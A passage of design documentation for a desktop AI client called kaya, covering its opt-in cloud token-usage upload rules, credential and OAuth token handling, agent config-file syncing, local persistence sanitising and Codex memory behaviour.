normal aggregation. A failed round writes none of these changes. Deleting the file does not retire an active open-bucket marker early; the marker is reclaimed only after its bucket falls below the current cloud retention boundary, following a successful sync. Successful syncs persist file-identified scan high-watermarks. For a new event whose timestamp lags the cursor, only bytes appended after that baseline and verified by physical membership join the window at their first sync and persist that fixed bucket; an already scanned prefix in the same file is never corrected again, a failed round persists neither the watermark nor correction state, and the event never moves buckets later. Account/legacy new-only boundaries do not apply this correction before their first successful sync, preserving the intentionally skipped partial bucket. Writes to a previous UTC day's file are covered by a bounded candidate scan driven by byte high-watermarks and current-bucket corrections; explicit history backfill retains and reuses that fixed bucket instead of sending the event again at its original lagging timestamp. Once an event file is confirmed deleted, its exclusion, correction and watermark metadata retires after a successful sync. On the round that actually retires the metadata, the sync first registers bucket exclusions for each old correction's fixed `bucket_start` (historical bucket spans **uniformly use the pre-cleanup state's deployment granularity** `bucket_size` rather than tracking each record's own granularity, the round's open bucket takes the current coverage granularity, and the longer span wins on a shared start) and only then clears the exclusion, correction and watermark records. These markers are written back only after every batch succeeds and the generation recheck passes, do not grow from round to round, retire with the existing `retention_floor`, and later buckets resume normal aggregation. Identity-isolated disable snapshots and state changes share one cross-process lock critical section, and repeated consent while already enabled does not retake the boundary. An old mismatch-pending receipt is verified against its original payload, then the legacy installation device and first-seen mappings are restored. An online re-enable after an offline pending boundary consumes fresh authorization coverage and replaces the snapshot. A bucket-size change under history suppression continues from the old cursor's bucket in the new size: re-send from that bucket start when it is entirely authorized, otherwise wait for the next bucket. Same-identity off/on cycles preserve an authorized cursor not yet synchronized, so a partial bucket cannot overwrite an older cumulative value. A later explicit full-history authorization sends complete cumulative buckets under that same device id, allowing the existing server upsert to replace rather than duplicate them. A trusted same-account off/on cycle still backfills its off period without shrinking the same device's cumulative buckets.
- **Separate history authorization**: `account_change` and `legacy_unverified` require a separate history action and confirmation. Local events are not separated by account and may include a previous account's usage. Enable and history confirmations bind to the reviewed deployment, account, login and authorization evidence generation. After waiting for in-flight work, the backend checks the scope again under the file lock. An A→B→A round trip or generation change rejects stale confirmation with zero enable/backfill; refresh and try again. Ordinary polling keeps scopes stable. Disabling needs no scope.
- **Irreversible revoke floor**: a currently revoked state has no history action. Explicit new consent creates a new device and raises persistent `revocation_floor` to at least that consent moment. Every upload/backfill takes the maximum of this floor and its other boundaries. Account changes including A→B→A, toggles, migration and history authorization cannot erase or lower it. Pre-revoke usage and the interval before new consent are never backfilled. Usage within a new authorized window may later receive separate history consent; the actual range can be shorter than 30 days, and the UI shows the limiting date.

**Cloud Token usage upload (implemented client-side on 2026-10-26, off by
default)**: the kaya client **ships** a cloud Token usage uploader, but it is
**off by default** — before the user logs in, or before the user explicitly
consents in Settings, **no ingestion request is ever made** (zero upload).
Ticking the switch in Settings → "Account" → "Cloud Token usage" first expands
a "what is uploaded / what is not uploaded" list; only "Confirm and enable"
takes effect. The consent version is recorded as `kaya-usage-upload-v2` (kept
in the local state file; **a version change voids the old consent and requires
one more confirmation**).

- **What is uploaded**: **usage buckets** aggregated by UTC hour or day. Each
  bucket = source (`chat` / `gateway`) + agent identifier + normalized
  provider key + model id + `prompt` / `completion` / `total` token counts +
  request count. **Bucket values are cumulative** (re-uploading the same bucket
  overwrites on the server instead of doubling it). The **device id is sent
  with every usage batch** as well (the `device_id` field of the batch
  envelope), so the server can attribute the usage to this device.
  The **device registration
  / update** (the request that registers or refreshes this device with the
  cloud, sent before the **first bucket** of every sync round that has
  buckets) has exactly
  four fields in its body: the device id, the operating system family
  (`macos` / `windows` / `linux`), the kaya app version and the consent
  version — the platform and the app version are **sent only with the device
  registration, never with the usage buckets**; the **hostname and hardware
  fingerprint are never uploaded** (the platform stops at the OS family).
  The registration is **idempotent** (registering the same device again only
  updates it), but it **is sent once per sync round that has buckets** — not
  only on the first consent.
- **The provider key has exactly four shapes** (`preset:<preset_id>` /
  `builtin` / `cli` / `custom`). The device-level `p_` provider id, custom
  provider names, `base_url`, custom request headers, API keys and OAuth
  tokens are **never uploaded**.
- **Normalization fallbacks are counted, logged locally as a warn, and never
  kept verbatim (2026-10-26)**: a `provider_id` that is neither `builtin` /
  `cli` / `custom` nor a complete `p_[0-9a-f]{8}` shape normalizes to
  `custom` (a complete `p_` shape with no library entry carrying a valid
  `preset_id` is a **normal** path — a custom provider, also `custom`, but
  **not** a fallback and **not** counted); a `model_id` that is empty after
  trimming, longer than 200 characters, or contains control characters
  normalizes to `default`. Events that hit a fallback are **counted only**
  in the sync log (`normalized_providers` / `normalized_models`; present on
  both the success and the failure path, and a non-zero count raises that
  record to warn level) — **no raw text, no per-event trail**. The fallback
  is itself the gate that stops "accidentally pasted base_url / over-long
  free text" from reaching the cloud.
- **Never uploaded**: conversation text, file contents and paths, repository
  information, the current working directory (cwd), hostname and hardware
  fingerprints, and the per-request raw event records. The login JWT is used
  only to authenticate requests and **never becomes part of the uploaded
  payload**.
- **Device identifier**: a randomly generated `d_` + 16 lowercase hex
  characters (created and persisted locally; no hardware information is
  collected). It is a stable installation identifier: **account switches and
  legacy migration do not rotate it**, and the cloud separates accounts by
  `user_id + device_id`. It is **not** rotated automatically after a cloud-side
  revoke — only an explicit re-consent produces a new one. Every account switch
  still **voids the old consent**, so there is **zero upload until the user
  confirms consent again**. Account isolation is carried by authorization
  windows rather than by changing the device id.
- **Initial consent and the history cap**: a first consent with no previous upload state may still backfill up to 30 days, bounded by available local records, cloud retention and the consent window. Account changes made while no state existed cannot be identified, so that history may include another account's usage; the preview discloses this. Existing schema v1 states instead follow the new-usage-only rule above. Buckets are cumulative, newest first, with the current bucket immediately eligible; the cursor advances only after all batches succeed. Retention is capped at 180 days; zero retention is an empty window, and clearly invalid server clocks are rejected.
- **Account observation** continues while upload is off. An observed change invalidates consent and isolates history without rotating the device. Separate history authorization and the immutable revoke floor follow the rules above.
- **Account switch / revoke**: after an observed account switch, old history is excluded by default (separate history consent remains subject to the revoke floor). Re-consent first requests cloud coverage and uses its `server_time` for the event floor and complete-bucket boundary; offline authorization resets both at the first sync coverage, while the device id stays stable. A later explicit full-history authorization overwrites buckets under that same device id. After the cloud revokes the device the client stops uploading immediately and shows "revoked", and only re-consenting restores it (new device identifier, new data only, with the current bucket immediately eligible). Once an account change is
  detected **no further cloud request is sent** (the device registration is
  sent only after the account generation check passes), and the old
  generation's result is never written back into the state. A 401 refresh replay
  likewise rechecks cancellation and generation before caching the fresh token
  or sending the second request, failing closed if the guard is missing;
  cancellation finishes as a skipped round.
- **Turning upload off does not delete cloud data**: the client has no cloud DELETE path. The existing Users DELETE only soft-revokes; purge removes usage buckets but retains device rows. The website currently has no revoke button. Historical device-list cleanup remains an external Users/website follow-up, not a completed effect of this upgrade.
- **Local cursor state**: the upload cursor, consent version, bound account,
  device id, bucket size, the bucket size of the last truly successful sync
  (`last_success_bucket_size` — `hour` / `day` metadata only, never uploaded and
  never part of the status DTO), backfill suppression reason, authorization boundary markers, event-file byte exclusion ranges and disabled snapshots, authorization evidence generation, migration receipt, irreversible revoke floor, the **event floor**
  (`events_not_before` = the consent moment of an **identity-isolated**
  re-consent), last successful sync time
  and the first-seen `provider_key` mapping are kept in
  `~/.kaya/usage/upload-<deployment>.json` (one per deployment — cn / intl are two
  separate clouds and accounts, so they must not share one state file; directory 0700 /
  file 0600 / atomic writes);
  concurrent kaya processes on the same machine are serialized by
  `~/.kaya/usage/upload-<deployment>.lock` (the lock covers the whole "re-read state under
  the lock → aggregate → all HTTP → write the cursor back" sequence). A
  corrupt or unreadable state file is fail-closed (uploading stops; the state
  is never rebuilt and reused). Failures **do not advance the cursor**, so the
  next round retries the same batch. The boundary exceptions are the first coverage
  at an identity boundary and a bucket-size change while history is suppressed:
  the next complete bucket is persisted before local
  aggregation, and a later failure never rolls that boundary back. **That boundary's bucket size does not count as "the bucket size of the last successful sync"**: the span of historical correction buckets for missing event files is taken from `last_success_bucket_size` only (local granularity metadata, `hour` / `day`, never uploaded and never part of the status DTO), which advances only after a fully successful round and never on a failed one. When an old state file lacks the field, the granularity change / authorization boundary first seeds the anchor with the **pre-change** bucket size using `last_sync_at` or non-empty clock-correction records, so the protection covers only rounds that happen **after the upgrade** — granularity mismatches already caused by older builds left no identifiable evidence and cannot be repaired after the fact. The cursor is monotonic **during ordinary
  sync rounds**. A new device after revoke and a trusted same-account full backfill
  may rebase at authorization; an explicit account/legacy full backfill also
  rebases to the cloud's current bucket after success so later deltas continue.
  New-only authorization instead starts at the next complete bucket,
  preventing a partial cumulative value from overwriting an older bucket. An unreadable
  **local usage file**
  (permissions / a directory in the way / I/O errors) and a single corrupt
  **line** are **two different things**: the former fails the **whole round**
  (zero ingestion, zero cursor advance) and is retried automatically after a
  backoff — a whole day of data is never silently dropped; the latter drops
  only that line and uploads the remaining buckets as usual. An unreadable
  **local model library** (corrupt / unreadable / structurally invalid) also
  fails the **whole round** (zero ingestion, zero cursor advance) — buckets
  must not be sent while the provider dimension mapping (`provider_key`
  normalization) is uncertain. From the uploader's point of view this is a
  **transient local I/O failure**, so it is retried automatically after a
  backoff (not a permanent error, automatic sync keeps running).
- **Diagnostic log**: the local app log only records **fixed error codes and
  counts** (batches / buckets / accepted / updated / discarded / skipped /
  normalization fallbacks); it never records bucket contents, timestamps,
  accounts, provider names, model lists or file paths. A record that hit a
  normalization fallback (see above) is raised to warn level and still holds
  counts only.
- **Scheduling**: the background worker checks the switch / account / backoff
  expiry / network recovery every 60 seconds, with a **fallback** minimum of
  5 minutes between two **actual** syncs. **Best-effort sync before exit**:
  `drainBeforeClose` triggers one `usage_upload_sync_now` before the app exits,
  sharing the 10-second drain budget with other shutdown work; failure never
  blocks exit, and there is zero network traffic while logged out, un-consented
  or revoked. On top of that, **usage-event driven
  near-real-time sync** (since 2026-10-26): once a usage event (chat and gateway
  both record through the same path) is **successfully persisted**, the upload
  worker wakes up and uploads one round after a **~5 s trailing debounce** that
  merges consecutive events (the event path is **not** subject to the 5-minute
  fallback interval; a failed write never triggers it). The event path bypasses
  **none** of the gates: backoff ladder / auto-pause / waiting for a login-state
  change / consent all still apply, and there is **zero network traffic** while
  logged out, un-consented or revoked. Events that arrive while an upload is in
  flight are recorded as pending and trigger one more round after the current
  one finishes (no lost notification, no concurrent upload). Consent / account
  changes / manual sync still wake the worker **immediately**, without the
  debounce. The "near-real-time" path is **not a hard real-time guarantee**: a round's aggregation
  window ends at the cloud's `coverage.server_time`, and an event written just after that
  bound is picked up by the **cursor window of a later round** (buckets are cumulative) —
  nothing is lost. After a **re-consent / account change** the runtime gates are reset, so the
  "at least 5 minutes between two actual syncs" rule no longer blocks the first
  upload. A cross-process lock conflict (another kaya process on the same machine is
  syncing) is treated as **routine contention** — the automatic path skips the round,
  **records no error and arms no backoff**; the pending data is kept and retried
  naturally. A manual sync does surface the error code in the status (the user can
  see that another kaya process is syncing) but still arms no backoff, so it can be
  retried immediately.
  **When the effective window lower bound is ahead of the cloud time** (the
  lower bound is the latest of the cursor, retention floor and event floor;
  an ordinary same-account toggle and an account switch move the cursor to the next
  usage bucket, while a same-identity toggle under identity isolation preserves
  the authorized cursor, with the watermark taken as `max(existing cursor, next bucket
  boundary)` — the cursor stays **monotonic** and is never pulled back, not even
  when the local clock was turned back; account-switch and legacy new-only
  re-consent requests coverage in the authorization command; offline fallback
  resets both event floor and cursor at the first sync coverage, while online
  authorization retains intervening complete buckets after delayed connectivity;
  a bucket-size change under history suppression derives a complete boundary
  from the old cursor and authorization floor),
  the aggregation window is empty ⇒ the round is **skipped**: zero aggregation,
  zero device registration and zero ingestion. Once the boundary is established,
  waiting rounds make no cursor write; the cursor-write exceptions are the
  first coverage and a suppressed bucket-size change, both persisted before aggregation (the cursor is
  **monotonic within a sync round** and must never be pulled back to the cloud
  time — that would backfill the events of the closed period). The waiting
  timestamp comes from that effective lower bound, not only from the persisted
  cursor. This **waiting period is not a "successful sync"**: it neither
  refreshes the "last successful sync" time nor clears an existing error code;
  it still counts toward the 5-minute fallback interval (otherwise the waiting
  period degenerates into a coverage poll every 60 seconds).
  **The event-driven path is throttled by that same 5-minute interval while
  the effective lower bound is ahead** (the event path is normally exempt so that uploads stay
  near-real-time, but every round during the waiting period is necessarily a
  "skip" — letting it through would turn the waiting period into a coverage
  request per usage event). Pending usage events are **not lost** during the
  waiting period: one more round runs automatically once the interval expires.
  **Mid-round 429 recovery**: backfill has a separate deployment-level rate
  limit (recommended: 10 requests per minute per user), so a bulk backfill may
  encounter a 429. On a 429 the client waits for the server's actual
  `Retry-After` and **re-sends the current batch**: the batches that already succeeded are **not**
  re-sent and the cursor is **not** advanced early (it moves only after every
  batch has succeeded); bucket values are cumulative, so re-sending the same
  batch is an idempotent overwrite that cannot double-count.
  **That wait can be interrupted**: when the user turns uploading off, the
  in-flight sync stops right away (at the request boundaries and during the
  wait); a cancellation is **neither an error nor a successful sync** (it does
  not refresh the "last successful sync" time, does not clear an existing
  error code and does **not** advance the cursor; pending usage events are
  kept), so the switch takes effect without waiting out the server's
  `Retry-After`. A round-level 429
  backs off per the server's `Retry-After` (each wait is clamped to a
  **1-hour ceiling**; after **60** consecutive 429 waits on one batch the
  client raises a retryable 429 to the round-level backoff ladder, so a huge
  server-supplied `Retry-After` can never hang one round forever while it
  holds the cross-process lock and the "Syncing…" state — the cursor has not
  advanced, so the next round re-sends the round's cumulative buckets and the
  overwrite stays idempotent),
  and 5xx plus network failures back off 1m → 2m → 4m → 8m → 16m. Failures
  while obtaining the login token are classified: network / timeout failures
  use the same backoff ladder (and retry automatically once the network
  recovers), a dead session waits for the next login-state change, and only
  other local permanent errors stop the automatic retries.
- **UI wording**: Settings shows the switch, the consent / revoked state, the
  **data-scope disclosure** (the purpose plus the automatic-sync note), a
  **separate note stating that the sign-in JWT is used for request
  authentication only**, the first-backfill progress, the last **successful**
  sync time (`last_sync_at` is persisted in local state and survives restart;
  account switches, legacy new-only authorization and revoke/re-consent clear it,
  while a trusted ordinary same-account re-enabling
  preserves it) — the value is a UTC RFC3339 string, and the **UI converts it
  to a readable local time in the machine's time zone** (a value that cannot be
  parsed is **kept verbatim**, so `Invalid Date` is never shown; `null` still
  shows "Never synced") — and the last failure (`last_error` is process-local). It also shows the latest
  result (`last_result`: `synced` / `no_new_data` / `waiting_next_bucket` /
  `already_syncing` / `skipped` / `error`), the updated bucket count, the fixed
  reason code `last_result_reason` for `skipped` (the wording distinguishes
  "some batches may have been sent before cancellation" from "nothing was
  sent") and the waiting cursor (also shown as a readable local time; the
  uploaded buckets / the cursor / the wire stay UTC RFC3339 — only the display
  layer changes), so "Sync now" distinguishes success, no new data, waiting,
  an existing run and failure. **Failures are shown as friendly wording**
  (each fixed error code maps to a localized explanation) while the **raw fixed
  code only remains in the `data-error-code` attribute for diagnostics** — the
  raw error string is never displayed; while a round is in flight a **separate**
  "Syncing…" badge is shown — it does **not** replace the on/off state badge
  (the user always sees whether the upload is on), and "Sync now" stays
  available as the manual fallback once the automatic sync finishes;
  **"backfilling" is only shown while the upload is actually enabled (consent
  valid) and the first backfill has not finished yet** — it is hidden while the
  upload is off or the consent version is stale. The front end **never touches
  a raw bucket** — the payload is aggregated locally on the Rust side.
- **Usage-event deployment ownership**: new desktop Chat and gateway events carry `cn` or `intl`, derived from the bundle identifier. Cloud aggregation accepts only its deployment. The standalone CLI has no cloud deployment selector: new events carry `local`, remain in local statistics, and are excluded from both CN and Intl cloud sync. Unknown tags are excluded. Legacy untagged events have unverifiable ownership and remain eligible in either deployment for compatibility; upgrading does not verify their identity. Backfill is capped at 30 days and limited by actual local records, retention and consent scope. Unrecorded or rotated-away history cannot be backfilled.
- **Cloud backup residue of ≤ 30 days** is guaranteed by the cloud account and
  usage service. The cloud endpoints belong to the official account/usage
  service, while the customer console dashboard belongs to the official web
  console; user-facing cloud data terms are governed by the corresponding
  website's privacy policy.

**Known boundary of chat temporary images (2026-10-03)**: the boot sweep is
per-process and targets the whole `~/.kaya/tmp-images` root — when the dev
app (`com.kaya.dev`) runs alongside prod, one side's boot sweep wipes the
other side's still-live tmp-images root, and the "send to agent" paths on
that side's already-sent messages dangle (the agent cannot read the file
when the button is clicked). Accepted as a design boundary: tmp-images
never promised to survive a process, and dev/prod parallelism only moves
that window from "restart" to "the other instance starts"; the images
still live only for the current session, with no additional exposure.

**App version metadata** (round-56, 2026-06-28): The `get_app_info` Tauri singleton
command reads version / product_name / git_commit / build_time / target triple /
identifier from `tauri::Builder` + `env!` macros, displayed by the Settings →
"About" page and the Chat empty state. **Not written to localStorage, not written to audit
JSONL, not written to disk** — purely in memory; re-read on restart. See
[`docs/superpowers/specs/2026-06-28-app-version-display-design.md`](./superpowers/specs/2026-06-28-app-version-display-design.md).

**API Key** is only sent in the LLM auth header. When it enters the conversation
JSON / audit JSONL it is processed as a scrub category. The audit log only
records "which provider was used", never the key contents.

**OAuth token rules (2026-10-17, Phase 3)**: same tier as an API Key — it only
goes into the LLM auth header (`Authorization: Bearer`) and is resolved by the
Rust `resolve_bearer` at send time (refresh near expiry; on a 401 force-refresh
and retry once). **The frontend structurally cannot see the token** (the
`provider_oauth_*` wire DTOs carry only state / user_code / verification URL /
fixed sentinels), and the IPC allowlist explicitly rejects `llm_oauth_*`
(generic `secret_get/set/delete` can neither read nor write that domain).
Sign-in state is **volatile**: the flow entry and the expired marker live only
in Rust process memory and are re-derived on restart from keychain token
presence; the frontend OAuth state cache (`oauthStates`) is not written to the
zustand persist store. **"Sign out" clears only the local keychain token and
in-memory state — the library file and `auth_kind` stay untouched, and no
server is notified** (the server-side token expires under its own policy).

**Agent config files are a projection of the model library (2026-09-10)**

The four agent config files kaya's "Use" button writes (`~/.claude/settings.json`,
`~/.kimi-code/config.toml`, `~/.config/opencode/opencode.json`,
`$CODEX_HOME/kaya.config.toml`) are no longer a **one-shot snapshot** — they are a
projection of the model library's current entries: adding / editing / deleting an
entry (`model_library_upsert` / `model_library_delete`) converges the difference
into them (`src-tauri/src/agent_model_sync.rs`).

- **The projection also covers thinking-effort keys (2026-10-24)**: the model library's
  thinking capability / effort levels are projected into each agent's native config —
  kimi `models.<alias>.support_efforts` / `default_effort`, the codex profile's
  `model_reasoning_effort`, opencode's `options.reasoningEffort` and `variants.<level>.reasoningEffort`, claude `env`'s
  `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL_SUPPORTED_CAPABILITIES`, and top-level
  `effortLevel`. Claude's ordinary defaults (low / medium / high / xhigh) have lower
  precedence than an in-session `/effort` selection. `max` is not projected persistently
  and remains available for session-only runtime configuration. The legacy highest-
  precedence `env.CLAUDE_CODE_EFFORT_LEVEL` is removed when managed config is migrated.
  These keys express **capability and level only** — no credential and no endpoint. Model
  metadata such as thinking capability and effort levels is also used for config-
  optimization analysis through the existing scrubbing pipeline (`model_metadata` in
  `agent_config_analyze`). With no declaration kaya removes the key instead of writing an
  empty value.
- **Deleting an entry removes the plaintext key from the agent config (privacy-positive)**:
  previously, deleting a library entry left base_url / model / the **plaintext API
  key** sitting in the agent config file, while the UI — seeing no matching entry
  in the list — reported "not in use". Secrets stayed on disk in plaintext while
  the interface claimed otherwise. Now deletion removes kaya's managed portion from
  the agent config (including the credential field kaya wrote); clearing an entry's
  key likewise removes the leftover plaintext key from the config file (the apply
  contract gained `clear_api_key` — under the old contract an empty `api_key` only
  meant "keep the existing key", with no way to express "clear it").
  **The convergence is limited to agents that are currently bound**: the binding
  record only exists as of v2.2.1, so if an entry was deleted **before the upgrade**
  (v2.2.0 and earlier), that config file has neither a binding nor a matching entry
  and kaya has no way to tell "I wrote this, so I should take it back" — such
  leftovers are **not cleaned up automatically** (un-applying without a binding would
  delete the user's own configuration). They are only recorded as one warn-level
  app_log entry (event `agent_binding_stale`, payload `agent_id` only, no endpoint
  values or keys); clicking Use once for that agent converges it, and going back to
  the pre-kaya values requires restoring the `.bak` by hand.
- **Writing the claude config removes a conflicting `ANTHROPIC_API_KEY` (write-site
  behaviour, 2026-09-10 review n4)**: claude-code's credential field is
  `ANTHROPIC_AUTH_TOKEN` (the de-facto standard for third-party gateways), and Claude
  Code treats a simultaneously present `ANTHROPIC_API_KEY` as conflicting — so the
  **write branch of apply** drops `ANTHROPIC_API_KEY` when it writes
  `ANTHROPIC_AUTH_TOKEN` (the usual practice of third-party gateway tools). This is de-conflicting on
  write, not "the key is kaya's to manage": the `clear_api_key` branch and un-apply
  **only remove the `ANTHROPIC_AUTH_TOKEN` kaya wrote itself, and never touch
  `ANTHROPIC_API_KEY`** — that key may be the user's own, never written by kaya, and
  deleting it would be destroying a user secret on their behalf.
- **The binding record holds no keys**: "who is using which entry" lives in the
  top-level `bindings` of the library file (since the 2026-10-16
  provider-hierarchy refactor the value is an object:
  `{"kimi-code": {"provider_id": "p_ab12cd34", "model_id": "kimi-k2-0905-preview", "via_gateway": true}}`)
  as an agent id → (provider id, model id) mapping only. API keys still live solely in the keychain
  (`llm_api_key_<providerId>`), so bindings introduce no new surface where secrets
  land on disk. Degradation is **per pair**: a top-level key that is not an object
  is treated as empty, while inside the object only the illegal pair is dropped and
  valid bindings survive (never the whole table — otherwise the next write would
  silently drop the user's other valid bindings). When nothing is left, the key is
  **removed** rather than left behind as an empty `{}` shell. The degradation itself
  is logged to app_log; reading the library never fails over it.
- **Sync touches only the parts kaya manages**: un-apply is precise about the keys
  kaya itself wrote (claude-code's managed env keys and the picker row marked
  `configured by kaya`; kimi-code's `providers."kaya-switch"` /
  `models."kaya-switch/main"` / `default_model` only when it equals the kaya alias;
  opencode's `provider.kaya` / the top-level `model` only when it carries the `kaya/`
  prefix; codex's profile and generated catalog files, plus the traces written
  directly into Codex's own config by pre-2026-09-09 versions — kaya's provider
  pointer / top-level model name / catalog pointer / the
  `[model_providers."kaya"]` block carrying a **plaintext bearer**). **The user's own
  fields, other providers and other picker rows are always preserved**; **sync
  (apply / un-apply) only acts on agents that have a binding** — an agent with no
  binding is never written to and never un-applied. Adoption and the stale-trace check
  (see below) do one **read-only** inspection of the config file of every **unbound**
  supported agent (to read the kaya marker and the current endpoint values): no content
  is written and the configuration is not changed — like every read path it may tighten
  an over-permissive legacy file's permissions to 0o600 (existing behaviour of
  `read_json_object` / `read_toml_table`). If every
  value already matches, not a single byte is written (no `.bak` noise). When a
  binding points at an entry that no longer exists (left by a crash or a power loss),
  the read path performs one un-apply and clears the binding — otherwise the UI would
  say "not in use" while the agent still used the deleted entry's endpoint and
  plaintext key.
- **The user's pre-apply values are not restored**: they were overwritten when kaya
  applied the config and exist nowhere anymore. un-apply means "remove the parts
  kaya manages, let the agent fall back to its own defaults", not "go back to the
  third-party provider the user had" — an explicitly documented product boundary
  (restore a `.bak` yourself if you want the old config back).
- **Startup and opening the panel never rewrite anything routinely**:
  `model_library_list` performs migration + identity adoption + dangling-binding
  cleanup, and `agents_model_config_get` performs adoption for a single agent before
  reading; neither adds, edits or deletes library entries. The orchestration's sync
  does run for all three commands, but **if every value already matches it writes not
  a single byte** — the only states it corrects are genuine drift (a binding still
  exists while the agent's config file was edited externally, which gets converged
  back) and dangling bindings (see above). Identity adoption: an upgrade user
  who configured an agent with "Use" before, but has no binding record, gets one only
  when the config file's current (base_url, model) uniquely matches exactly one
  resolvable entry; 0 matches (the user's own config) or ≥2 (ambiguous) are never
  adopted. A wrong binding is worse than none: it would let the next library change
  overwrite the user's own configuration. Adoption also requires a **marker kaya
  itself wrote** in that file (claude's `configured by kaya` picker row / kimi's
  `providers."kaya-switch"` / opencode's `provider.kaya` / codex's profile or the
  legacy base config's `model_provider = "kaya"`) — **a hand-written config is never
  claimed**, even when its endpoint matches a library entry word for word, so deleting
  that entry cannot take the user's own base_url / model / plaintext credential with
  it. A marker that cannot be read counts as a failure, never as "no marker".
  **When the endpoint was edited so that it matches no entry, or the matching entry was
  deleted, that agent is not adopted** — the panel shows no "In use" (and no drift notice
  either: `isDrifted` requires an active binding, and with no binding there is no entry to
  compare against) and later convergence never overwrites it; clicking Use once for that
  agent re-establishes the binding.
- **Observable**: sync actions are recorded in app_log (tag `models`, event
  `agent_model_sync`; the payload carries agent_id / provider_id / action and **no
  secrets**); adoption / sync failures are logged only and never block a library
  command (the same policy as "migration failure does not block"), and they are
  **best-effort per agent** — one agent failing to read or write does not affect the
  others (the failed binding is kept and retried on the next action). The plaintext
  key comparison (`current_api_key`) is used inside sync only and **never crosses the
  IPC boundary**; the only two key-related fields in `ModelConfigStatus` are booleans
  — `has_api_key` (does the agent config hold a key) and `entry_key_present` (**does
  the bound entry have a key in the keychain**; `null` when there is no binding, the
  agent is unsupported, or the keychain read failed, in which case it takes no part in
  the panel's mismatch check). **Presence only, never the key value.** There is also
  `agent_binding_stale` (warn level; see the "deleting an entry" bullet above — a
  leftover config carrying a kaya marker with no entry left in the library; its
  payload is likewise only `agent_id`). It reports and never changes anything:
  automatic cleanup would delete the user's own configuration.

**Sanitize before persistence** (`src/lib/messagesPersist.ts`):
- The `reasoning` field is **not stored** in localStorage — the display-layer
  chain of thought lives only in the audit JSONL, and is discarded on page
  reload (prevents the localStorage 5 MB cap from blowing up + reasoning is
  too long to be worth caching). Note the distinction from the Rust-side
  conversation store (since 2026-09-16): the `reasoning` of assistant messages
  in `~/.kaya/conversations/*.json` is **always persisted, regardless of the
  thinking display toggle** — upstream models (DeepSeek v4 default-thinking,
  Kimi k2.6+/MiniMax M2+ always-on) emit reasoning_content even when thinking
  is OFF and require it echoed back verbatim on the next request; dropping it
  triggers a 400 "reasoning_content must be passed back" after many tool-call
  rounds. The display gate lives at the agent loop's event emission layer
  (with thinking OFF the frontend still renders no thinking blocks);
  persistence exists solely to satisfy the echo contract. The data never
  leaves the machine and stays under the same on-disk permissions and scrub
  rules.
- `toolCalls.outputFull` is not stored (the ephemeral "expand" copy; can be
  regenerated by re-running the command)
- `retryText` is not stored (v2.3.3 review R2): the verbatim user-input
  snapshot pinned onto an error banner's "retry" button is **unscrubbed**, and
  after reload the button doesn't render anyway (the `lastSentText` it falls
  back to is a runtime field, null after refresh) — persisting it would only
  write plaintext user text into localStorage with no functional benefit. The
  strip happens only at the persistence boundary; in-memory retry within the
  current session is unaffected.
- `toolCalls.output > 30KB` is truncated to 30 KB and tagged
  `outputTruncated: true`

The `Message.kind` field is preserved (banner messages survive reload — the
user keeps seeing the "tool-call budget exhausted" notice).

**Scheduled-task prompt retention differs from chat messages** (v2.1.12,
R2-G6): chat messages are scrub-first — the user-input guard scrubs before
anything enters the store / audit, so what lands on disk is the scrubbed
text. A scheduled task's prompt is configuration the user wrote themselves
in the Settings form, and is kept **verbatim** in local `localStorage` (not
scrubbed, never leaves the local machine boundary); scrubbing runs at fire
time on the way out (the same user-input guard at the `runAgent` entry:
scrub → truncate → then into `llm_chat`). In other words: verbatim
retention ≠ verbatim transmission — the outbound path is exactly the same
as a hand-typed chat message. **Transmission-side note (2026-09-03
review; queue_snapshot added 2026-09-19)**: `schedule_manage`'s list output (the task snapshot, including
a 40-character preview of each prompt), `task_list`'s task-list snapshot,
and `task_queue`'s queue snapshot (`queue_snapshot`, carrying each task's
title / brief / state) follow the same precedent — the content is the user's
own data and
reaches the LLM provider verbatim, without scrubbing (scrubbing is
self-managed per tool; these three tools deliberately do not invoke it).

**Directory-level defense-in-depth and the remaining v3.0.7 persistence /
ingress hardening (2026-10-08)**: `kaya-core::data_root` is the unified
directory-permission entry point — the `~/.kaya/` root and known
subdirectories are created at 0o700, and boot tightens already-existing
over-permissive directories (directories only, never files; missing
subdirectories are not pre-created; best-effort). Unix-only: Windows has no
per-app file isolation (it relies on NTFS default ACLs and the Credential
Manager — an inherent platform limitation; the 0o600 caliber stated
elsewhere in this document is macOS semantics, stated honestly here). The
same batch: ① the CLI REPL's history persistence and input guard now
delegate to the full `apply_user_input_guard` (Strict level — previously
only PEM + `sk-` were covered, so a GitHub PAT etc. would land in the
history file verbatim); the CLI input-guard level is fixed at Strict,
aligned with the desktop (the output-scrub level still respects CLI
configuration); ② `control_grant_respond` gains a pending-state-machine
gate — an approval without a matching pending grant request is denied
outright, an approval matching an existing grant with the same (tab, agent,
pid) fingerprint passes idempotently, and deny is not subject to the gate
(IM / remote card approvals take an independent path with their own
fingerprint TTL checks and are unaffected; clicking a leftover grant card
revived after a restart yields an error message instead of a silent
authorization); ③ upstream error details of both the builtin `/chat` and
BYOK now uniformly pass `sanitize_upstream_message` (JWT stripping → Strict
scrub → truncation) before reaching the screen or IM — the BYOK
ProviderError arm previously lacked even JWT stripping, so a malicious
upstream could plant echo content in a 4xx/5xx body that landed in the
conversation and on IM.

### 8.1 Codex native long-term memory

Local Codex version and signature checks do not query npm. When you request a managed install or update, Kaya uses your app proxy settings to fetch public release metadata and a prebuilt package from `registry.npmjs.org`. These requests contain no chat, project or memory content.

Desktop Chat runs the official Codex App Server installed on this computer. Projects, models and accounts that use the same local Kaya data directory share `~/.kaya/codex/`. Switching accounts retires the previous process and gateway grants before a new session starts. Kaya does not use the terminal's personal `~/.codex/` as a source for shared memory.

- Automatic memory is always on. Codex extracts, consolidates and recalls memories asynchronously from eligible persistent threads. Memory uses the selected model route through the local gateway. The current provider may receive conversations, tool results and memories, including information learned before switching providers. Asking Chat to remember something does not guarantee immediate storage.
- Shared memory reads status only. Tools → Memory requests a scrubbed summary. `/memory stats` shows status and consolidated thread counts when available.
- Upgrades do not carry over earlier opt-outs. Clearing memory advances the persistent erasure generation and removes the shared Codex Home. Codex can then learn from new conversations. If another process holds the lock or ownership cannot be verified, cleanup remains pending. At startup and during idle cleanup, Kaya checks the generation and cleanup receipt in the host control directory and retries without requiring a login or a model request. Kaya display history, personal terminal settings and files from retired memory stores are outside this operation. Old files are not imported.
